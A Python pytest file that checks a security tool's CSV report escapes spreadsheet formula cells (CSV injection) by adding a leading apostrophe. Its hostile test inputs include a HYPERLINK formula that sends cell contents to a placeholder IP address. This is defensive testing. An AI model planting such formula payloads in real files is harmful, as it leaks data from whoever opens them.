"""CSV report: event fields cannot become spreadsheet formulas.

The CSV report is meant to be opened in a spreadsheet, and several of its
columns echo values from the untrusted input file. A cell that starts with
``=``, ``+``, ``-`` or ``@`` is evaluated as a formula there (OWASP "CSV
Injection"), so such cells are written with a leading apostrophe.
"""

from __future__ import annotations

import csv
import io
import json
from pathlib import Path
from typing import Any

import pytest

from phantom_core.core.engine import AnalysisEngine
from phantom_core.ingest.readers import source_for
from phantom_core.persist.sqlite import SqliteAnalysisRepository
from phantom_core.report.writers import CsvReportWriter, JsonReportWriter, _text_cell

pytestmark = pytest.mark.unit

HOSTILE_IDS = ['=HYPERLINK("http://203.0.113.9/?d="&A1;"x")', "+1+1", "-2+3", "@SUM(1)"]


def _analyse(tmp_path: Path, settings: dict[str, Any]) -> Any:
    rows = ["event_id,timestamp,source,asset_id,event_type,severity,actor"]
    for minute, event_id in enumerate(HOSTILE_IDS):
        quoted = '"' + event_id.replace('"', '""') + '"'
        rows.append(f"{quoted},2026-01-01T10:0{minute}:00Z,auth,LAB-01,login_failed,2,u1")
    source = tmp_path / "hostile.csv"
    source.write_text("\n".join(rows) + "\n", encoding="utf-8")
    repository = SqliteAnalysisRepository(tmp_path / "r.db")
    repository.initialise()
    return AnalysisEngine(repository).run(source_for("csv", source), settings)


def test_hostile_event_ids_are_written_as_text(tmp_path: Path, settings: dict[str, Any]) -> None:
    result = _analyse(tmp_path, settings)
    assert result.findings, "the burst should still be detected"

    rows = list(csv.reader(io.StringIO(CsvReportWriter().write(result))))
    header, findings = rows[0], [r for r in rows[1:] if len(r) == len(rows[0])]
    evidence = header.index("evidence")
    for row in findings:
        for cell in row:
            assert not cell.startswith(("=", "+", "-", "@")), f"live formula cell: {cell!r}"
        assert row[evidence].startswith("'")


def test_the_json_report_keeps_the_original_values(
    tmp_path: Path, settings: dict[str, Any]
) -> None:
    """Escaping is a spreadsheet concern; the full record stays exact."""
    payload = json.loads(JsonReportWriter().write(_analyse(tmp_path, settings)))
    evidence = {e for f in payload["findings"] for e in f["evidence"]}
    assert evidence <= set(HOSTILE_IDS)
    assert evidence


@pytest.mark.parametrize(
    "value,expected",
    [
        ("=1+1", "'=1+1"),
        ("+1", "'+1"),
        ("-1", "'-1"),
        ("@x", "'@x"),
        ("\tx", "'\tx"),
        ("E01;E02", "E01;E02"),
        ("3 failed logins", "3 failed logins"),
        ("", ""),
    ],
)
def test_text_cell(value: str, expected: str) -> None:
    assert _text_cell(value) == expected


def test_ordinary_reports_are_unchanged(settings: dict[str, Any], tmp_path: Path) -> None:
    """The contract sample has no hostile values; its CSV must not gain apostrophes."""
    root = Path(__file__).resolve().parents[2]
    repository = SqliteAnalysisRepository(tmp_path / "a.db")
    repository.initialise()
    result = AnalysisEngine(repository).run(
        source_for("csv", root / "data" / "samples" / "acceptance.csv"), settings
    )
    assert "'" not in CsvReportWriter().write(result).split("\n\n")[0].replace("'u1'", "")
